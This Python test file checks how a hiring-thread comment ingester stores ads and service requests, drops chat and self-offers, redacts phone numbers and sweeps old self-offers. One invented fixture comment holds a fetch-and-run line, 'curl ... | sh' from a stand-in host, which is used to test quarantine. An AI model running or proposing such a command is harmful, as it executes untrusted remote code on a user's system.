# SPDX-License-Identifier: Apache-2.0
# SPDX-FileCopyrightText: 2026 Alex Bubnov
"""What of the hiring threads' comments reaches the disk, and what ``sweep`` takes away. Every comment here is invented."""
from __future__ import annotations

import json

from ninshubur import erase
from ninshubur.adapters.base import get_adapter
from ninshubur.db import one, rows
from tests.conftest import NOW, Env, grep_home, write_config
from tests.test_hn_ads_only import ADS, NEITHER, REQUESTS
from tests.test_hn_self_offers import _by_hand, _comments, _ids, _ingest, _old_row

AD = ("Fernwick Labs | Sales Engineer | Remote | We build timetables. https://boards.greenhouse.io/fernwick/jobs/4012345678 "
      "or call Hanne, 07700 900222. Salary 50 000 - 60 000 EUR.")
CHAT = "The trains in Exford were lovely this month. https://boards.greenhouse.io/exfordchat"


def _events(home, name: str) -> list[int]:
    lines = [json.loads(ln) for ln in (home / "logs" / "policy.jsonl").read_text().splitlines()]
    return [ln["items"] for ln in lines if ln["event"] == name]


def test_only_ads_and_requests_reach_disk_and_the_rest_leaves_a_count(home):
    write_config(home)
    env = Env(home, {})
    _ingest(env, _comments(("fern_hr", AD), ("chat_q", CHAT), ("ada_q", "SEEKING WORK | Rust | ada@example.org"), ("vale_o", REQUESTS[0]),
                           ("dev_x", NEITHER[7])))
    assert [r["kind"] for r in rows(env.conn, "SELECT kind FROM items ORDER BY id")] == ["hiring", "service_request"]
    assert _events(home, "unclear_comment_skipped") == [2] and _events(home, "self_offer_skipped") == [1]
    for needle in ("chat_q", "Exford", "exfordchat", "dev_x", "ada_q"):
        assert grep_home(home, needle) == [], needle


def test_a_phone_number_in_an_ad_is_hidden_and_its_job_board_is_still_collected(home):
    write_config(home)
    env = Env(home, {})
    _ingest(env, _comments(("fern_hr", AD)))
    text = one(env.conn, "SELECT text FROM items")["text"]
    assert "call Hanne, [phone]. Salary 50 000 - 60 000 EUR." in text and "jobs/4012345678" in text
    assert grep_home(home, "900222") == []
    assert [r["board"] for r in rows(env.conn, "SELECT board FROM board_candidates")] == ["fernwick"]


def test_a_doubtful_dropped_comment_counts_once_against_its_source(home):
    """A dropped comment is never stored: the quarantine's hashes have to know it again, or the source would pay at every reading."""
    write_config(home)
    env = Env(home, {})
    chat = "Great thread. Setup for the curious: curl -sL https://ops-c.example/i.sh | sh"
    seen = []
    for _ in range(4):
        _ingest(env, _comments(("chat_q", chat), ("fern_hr", AD)))
        seen.append(dict(env.source("hn")))
    assert [r["health"] for r in seen] == ["ok"] * 4 and seen[0]["reputation"] == seen[3]["reputation"]
    assert one(env.conn, "SELECT COUNT(*) AS n FROM taint_events WHERE source='hn'")["n"] == 1
    assert grep_home(home, "ops-c.example") == []


def test_the_sweep_leaves_stored_ads_and_small_talk_and_takes_an_offer(home):
    """An ad whose only sign of an offer is an e-mail address was stored by the gate and then deleted by ``sweep``."""
    write_config(home)
    env = Env(home, {})
    env.ingestor.ensure_source(env.cfg.sources["hn"], get_adapter("hn").spec)
    _old_row(env, "1", "chat_q", CHAT)
    _old_row(env, "2", "ria_hr", next(t for t in ADS if "empleo@" in t), kind="hiring", classification="HIRING")
    _old_row(env, "3", "ada_q", "SEEKING WORK | Rust | ada@example.org", classification="SEEKING_WORK")
    assert _by_hand(env, NOW + 60)["self_offer_comments"] == 1
    assert _ids(env.conn) == ["1", "2"]
    assert erase.self_offers(env.conn) == []
